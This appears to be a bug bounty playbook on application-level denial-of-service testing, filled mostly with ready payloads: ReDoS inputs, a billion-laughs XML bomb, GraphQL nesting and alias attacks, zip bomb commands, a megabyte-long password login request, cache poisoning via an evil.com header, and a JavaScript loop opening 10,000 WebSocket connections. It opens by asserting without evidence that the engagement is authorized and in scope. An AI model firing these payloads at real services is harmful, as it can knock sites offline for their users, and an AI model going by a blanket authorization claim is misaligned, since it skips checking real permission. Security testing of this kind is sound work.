# Denial of Service (DoS) — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **ReDoS** — User input in regex patterns, search fields, validation rules
2. **XML Bomb** — XML parsing endpoints accepting user-supplied XML
3. **Large Payload** — Endpoints accepting files, text, or JSON without size limits
4. **GraphQL Complexity** — Deeply nested queries, alias abuse, recursive fragments
5. **API Rate Exhaustion** — Endpoints without rate limiting on expensive operations
6. **Zip/Decompression Bomb** — File upload with archive extraction
7. **Recursive Lookups** — DNS, LDAP, or API endpoints with circular references
8. **PDF/Image Processing** — Server-side rendering with crafted inputs
9. **Hash Collision** — Hash table implementations vulnerable to collision attacks
10. **WebSocket Flooding** — Unlimited connections or message rate on WebSocket endpoints
11. **Cache Poisoning DoS** — Poisoning cache with error responses for valid URLs
12. **Mermaid/SVG Rendering** — Complex diagrams causing server-side rendering hangs
13. **Password Hashing** — Bcrypt/scrypt with extremely long passwords
14. **Infinite Loops** — Template rendering, macro expansion, recursive includes
15. **Resource Locking** — Database locks, file locks from concurrent requests

## Testing Methodology

### Step 1: ReDoS (Regular Expression DoS)

**Identify regex patterns in:**
- Search functionality
- Input validation (email, URL, phone)
- Pattern matching features
- Content filtering/moderation

**Evil regex patterns (exponential backtracking):**
```
# Pattern: (a+)+$
# Payload: "aaaaaaaaaaaaaaaaaaaaa!"
# Each additional 'a' doubles processing time

# Pattern: (a|aa)+$
# Payload: "aaaaaaaaaaaaaaaaaaaaa!"

# Pattern: (.*a){x}  where x > 10
# Payload: "aaaaaaaaaaaaaaa!"
```

**Common vulnerable patterns:**
```
# Email validation: ^([a-zA-Z0-9])(([\-.]|[_]+)?([a-zA-Z0-9]+))*(@)
# Payload: "aaaaaaaaaaaaaaaaaaaaaaaa!"

# URL validation: ^(https?://)?([a-zA-Z0-9]+\.)+[a-zA-Z]{2,}
# Payload: "http://aaaaaaaaaaaaaaaaaa!"

# File path: ^(.+\/)*(.+)$
# Payload: "/a/a/a/a/a/a/a/a/a/a/a/a/a/a/a/a/a!"
```

**Testing approach:**
```
1. Send normal input → note response time (e.g., 200ms)
2. Send crafted input that causes backtracking
3. Gradually increase payload length
4. If response time grows exponentially → ReDoS confirmed
5. Demonstrate: 10 chars = 200ms, 20 chars = 2s, 25 chars = 60s
```

### Step 2: XML Bomb (Billion Laughs)

```xml
<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
  <!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">
  <!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">
  <!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;">
  <!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;">
  <!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">
]>
<root>&lol9;</root>
<!-- Expands to ~3GB in memory from a few hundred bytes -->
```

**Quadratic blowup variant (bypasses entity limits):**
```xml
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY x "AAAA....(40KB of A's)....AAAA">
]>
<root>&x;&x;&x;&x;&x;&x;&x;&x;&x;&x;....(repeat 40K times)</root>
<!-- Server allocates 40KB * 40K = 1.6GB -->
```

### Step 3: GraphQL Complexity Attacks

**Deeply nested queries:**
```graphql
query {
  user(id: 1) {
    friends {
      friends {
        friends {
          friends {
            friends {
              friends {
                name
              }
            }
          }
        }
      }
    }
  }
}
```

**Alias abuse (field duplication):**
```graphql
query {
  a1: user(id: 1) { name email }
  a2: user(id: 2) { name email }
  a3: user(id: 3) { name email }
  # ... repeat 1000+ times
  a1000: user(id: 1000) { name email }
}
```

**Recursive fragment (circular reference):**
```graphql
fragment UserFields on User {
  name
  friends {
    ...UserFields  # Infinite recursion if not depth-limited
  }
}
query { user(id: 1) { ...UserFields } }
```

**Introspection DoS:**
```graphql
query {
  __schema {
    types {
      fields {
        type {
          fields {
            type {
              fields {
                name
              }
            }
          }
        }
      }
    }
  }
}
```

### Step 4: Zip/Decompression Bomb

```bash
# Create a zip bomb
dd if=/dev/zero bs=1M count=1024 | gzip > bomb.gz
# 1MB compressed → 1GB decompressed

# Nested zip bomb (42.zip style)
# 42KB compressed → 4.5PB when fully extracted (nested zips)

# Tar bomb
tar czf bomb.tar.gz $(python3 -c "print('A'*255)" | tr -d '\n')
# Filename overflow / path traversal in extraction
```

### Step 5: Long Password DoS (Bcrypt/Scrypt)

```
# Bcrypt processes entire input before hashing
# 72-byte limit in most implementations, BUT:
# If server pre-hashes (SHA-256(password) → bcrypt), no limit

# Send 1MB password to login endpoint:
POST /api/login
{"email": "test@test.com", "password": "A" * 1000000}

# If server uses bcrypt without length limit:
# Single request may take 10+ seconds
# 10 concurrent requests = server unresponsive
```

### Step 6: Cache Poisoning DoS

```
# Poison cache with error response for valid URL
# Unkeyed header causes different response:
GET /important-page
X-Forwarded-Host: evil.com
# Server returns error/redirect, cached for all users

# Poisoned response replaces valid page in cache
# All users now get error when accessing /important-page
# Impact: site-wide outage for specific pages
```

### Step 7: Application-Level DoS

**Expensive search operations:**
```
# Wildcard search triggering full table scan
?search=*&limit=99999999
?search=%25%25%25  # SQL LIKE with many wildcards

# Sorting by computed field
?sort=COMPLEX_EXPRESSION
```

**Export/report generation:**
```
# Generate massive report
/api/export?from=2000-01-01&to=2099-12-31&format=xlsx
# Server tries to generate multi-GB report
```

**Image/PDF processing:**
```
# Upload SVG with complex filters
<svg><filter id="f"><feGaussianBlur stdDeviation="100"/></filter>
<rect filter="url(#f)" width="10000" height="10000"/></svg>

# PDF with many pages
# Mermaid diagram with thousands of nodes
```

**Webhook/notification loops:**
```
# Configure webhook A → fires webhook B → fires webhook A
# Infinite loop of HTTP requests
```

### Step 8: WebSocket DoS

```javascript
// Open many connections
for (let i = 0; i < 10000; i++) {
  new WebSocket('wss://target.com/ws');
}

// Send large messages
ws.send('A'.repeat(100 * 1024 * 1024));  // 100MB message

// Rapid-fire small messages
setInterval(() => ws.send('ping'), 1);
```

## Impact Demonstration
- Show response time degradation (normal: 200ms → DoS: 60s+)
- Show server becomes unresponsive to other users
- Show memory consumption spikes
- Document recovery time after attack stops
- Keep PoC minimal — demonstrate with single request if possible, NOT sustained flood

## Important Notes
- Application-level DoS (ReDoS, XML bomb, complexity attacks) are typically accepted in bounty programs
- Network-level DoS (SYN flood, amplification) is NEVER in scope
- Always use minimal PoC — single request showing impact, not sustained attack
- Some programs require "single request DoS" — one request causes significant delay

## References
- 239 DoS writeups catalogued from bug bounty reports
- ReDoS in Cloudflare WAF (CVE-2019-1010259)
- GraphQL complexity attacks (Shopify, GitLab reports)
- XML quadratic blowup attack (PortSwigger)
- Mermaid rendering DoS on GitHub/GitLab
